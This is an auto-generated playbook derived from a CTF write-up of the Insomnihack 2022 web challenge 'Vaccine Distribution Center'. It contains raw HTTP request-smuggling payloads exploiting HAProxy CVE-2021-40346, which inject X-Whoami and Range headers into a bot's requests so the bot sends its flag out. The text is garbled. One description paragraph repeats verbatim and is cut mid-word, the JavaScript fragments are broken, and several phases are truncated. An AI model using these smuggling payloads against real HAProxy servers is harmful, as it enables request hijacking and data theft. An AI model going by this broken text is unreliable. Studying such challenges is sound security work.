# Vaccine Distribution Center

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-276466B1FB69FDC3`
> Repository: p4-team/ctf
> Original path: 2022-03-25-insomnihack-finals/vaccine-distribution-center/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2022-03-25-insomnihack-finals/vaccine-distribution-center/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2022 03 25 Insomnihack Finals
**Difficulty:** 

## Description

index.php script.js The VIP-bot visits the webpage with the correct cookies set, so isvip variable will be set and vaccine variable will be assigned with the value of the flag. After 10 seconds the script will be loaded that will send the flag to the server specified in the identity variable (which takes its value from X-Whoami HTTP header), if the condition: This leads us to two conclusions: 1. We need to force VIP-bot to send the correct value of X-Whoami header 2. We need to bypass the JS check (or wait until 2022-06-06, but it's long after the CTF ends :( )

## Concept

index.php script.js The VIP-bot visits the webpage with the correct cookies set, so isvip variable will be set and vaccine variable will be assigned with the value of the flag. After 10 seconds the script will be loaded that will send the flag to the server specified in the identity variable (which takes its value from X-Whoami HTTP header), if the condition: This leads us to two conclusions: 1. We need to force VIP-bot to send the correct value of X-Whoami header 2. We need to bypass the JS check (or wait until 2022-06-06, but it's long after the CTF ends :( )

## Objective

Reproduce the documented solution for Vaccine Distribution Center and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Backend
- Backend (command 2)
- Backend (command 3)
- VIP

## Tools

python, file

## Phases

### analysis: Backend

index.php script.js The VIP-bot visits the webpage with the correct cookies set, so isvip variable will be set and vaccine variable will be assigned with the value of the flag. After 10 seconds the script will be loaded that will send the flag to the server specified in the identity variable (which takes its value from X-Whoami HTTP header), if the condition: This leads us to two conclusions: 1. We need to force VIP-bot to send the correct value of X-Whoami header 2. We need to bypass the JS che

Documented artifact:

        var identity = '';
        

...

        function getScript() {
                var s = document.createElement("script");
                s.setAttribute("src","./script.js");
                document.body.appendChild(s);
        }
        setTimeout("getScript()",10000);

### analysis: Backend (command 2)

index.php script.js The VIP-bot visits the webpage with the correct cookies set, so isvip variable will be set and vaccine variable will be assigned with the value of the flag. After 10 seconds the script will be loaded that will send the flag to the server specified in the identity variable (which takes its value from X-Whoami HTTP header), if the condition: This leads us to two conclusions: 1. We need to force VIP-bot to send the correct value of X-Whoami header 2. We need to bypass the JS che

```js
if (!isvip || Date.now()  {
        console.log(response.json());
        });
}

//OK, it's time to give you the vaccine!
setTimeout("getVaccine()",1000);
```

### analysis: Backend (command 3)

index.php script.js The VIP-bot visits the webpage with the correct cookies set, so isvip variable will be set and vaccine variable will be assigned with the value of the flag. After 10 seconds the script will be loaded that will send the flag to the server specified in the identity variable (which takes its value from X-Whoami HTTP header), if the condition: This leads us to two conclusions: 1. We need to force VIP-bot to send the correct value of X-Whoami header 2. We need to bypass the JS che

Documented artifact:
if (!isvip || Date.now() < new Date("2022-06-06")) {

### analysis: VIP

This looks standard for a client-side web challenge. However, we don't control the URL the bot visits (it only visits the main page), so it suggests looking for Cache Poisoning or Request Smuggling vulnerabilities.

```python
#!/usr/bin/python3
from selenium import webdriver
from selenium.webdriver.common.keys import Keys
from selenium.webdriver.chrome.options import Options
import os
import time
import traceback
chrome_options = Options()
chrome_options.headless = True
chrome_options.add_argument('--no-sandbox')

while True:
    try:
        driver = webdriver.Chrome("/chromedriver", options=chrome_options)
        driver.set_page_load_timeout(30)
        driver.get("http://frontend/")
        time.sleep(1)
        driver.add_cookie({"name": "VIP_CODE", "value":os.environ.get("VIP_CODE"),"httpOnly": True})
        driver.get("http://frontend/")
        time.sleep(30)
        driver.close()
    except:
        traceback.print_exc()
```

### exploitation: Injecting X-Whoami header

With a little bit of googling we find out that this version of HAProxy is vulnerable to request smuggling with CVE-2021-40346. The vulnerability is described in detail at https://jfrog.com/blog/critical-vulnerability-in-haproxy-cve-2021-40346-integer-overflow-enables-http-smuggling/ By sending the following payload: we can make the second request to be stored in a buffer until the next request is made, effectively making it the prefix of the next request. This means, if the VIP makes a connectio

Documented artifact:
POST /index.html HTTP/1.1
Host: example.com
Content-Length0aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa:
Content-Length: 42

GET / HTTP/1.1
X-Whoami: 1295505720
DUMMY:

### exploitation: Injecting X-Whoami header (command 2)

With a little bit of googling we find out that this version of HAProxy is vulnerable to request smuggling with CVE-2021-40346. The vulnerability is described in detail at https://jfrog.com/blog/critical-vulnerability-in-haproxy-cve-2021-40346-integer-overflow-enables-http-smuggling/ By sending the following payload: we can make the second request to be stored in a buffer until the next request is made, effectively making it the prefix of the next request. This means, if the VIP makes a connectio

Documented artifact:
GET / HTTP/1.1
Host: frotend
Cookie: VIP_CODE=

### exploitation: Injecting X-Whoami header (command 3)

With a little bit of googling we find out that this version of HAProxy is vulnerable to request smuggling with CVE-2021-40346. The vulnerability is described in detail at https://jfrog.com/blog/critical-vulnerability-in-haproxy-cve-2021-40346-integer-overflow-enables-http-smuggling/ By sending the following payload: we can make the second request to be stored in a buffer until the next request is made, effectively making it the prefix of the next request. This means, if the VIP makes a connectio

Documented artifact:
GET / HTTP/1.1
X-Whoami: 1295505720
DUMMY:GET / HTTP/1.1
Host: frotend
Cookie: VIP_CODE=

### exploitation: Bypassing the condition in script.js

After a few hours of looking for some clever JS solution it was clear to me that there is no way to bypass the date check on JS level. However, it was possible to request only the part of the file with Range header (https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Range). By sending the following header while requesting the script.js file: We can inject it in the same way as we injected X-Whoami header in the first part. The payload will be:

Documented artifact:
Range: bytes=152-1023

### exploitation: Bypassing the condition in script.js (command 2)

After a few hours of looking for some clever JS solution it was clear to me that there is no way to bypass the date check on JS level. However, it was possible to request only the part of the file with Range header (https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Range). By sending the following header while requesting the script.js file: We can inject it in the same way as we injected X-Whoami header in the first part. The payload will be:

Documented artifact:
POST /index.html HTTP/1.1
Host: example.com
Content-Length0aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa:
Content-Length: 52

GET /script.js HTTP/1.1
Range: bytes=152-1023
DUMMY:

### flag_recovery: Getting the flag

Now we need to keep sending payloads for injecting X-Whoami and Range header and hope to win the following race: 1. We poison the backend with first payload 2. The VIP-bot visits the webpage and loads index.php with X-Whoami header provided by us 3. The VIP-bot waits 10 seconds before loading script.js 4. During those 10 seconds we inject the second payload. 5. The VIP-bot loads the script with injected Range header, bypasing the date check at the beginning of the file. If we did the following o

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `p4-team/ctf`
- Path: `2022-03-25-insomnihack-finals/vaccine-distribution-center/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2022-03-25-insomnihack-finals/vaccine-distribution-center/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
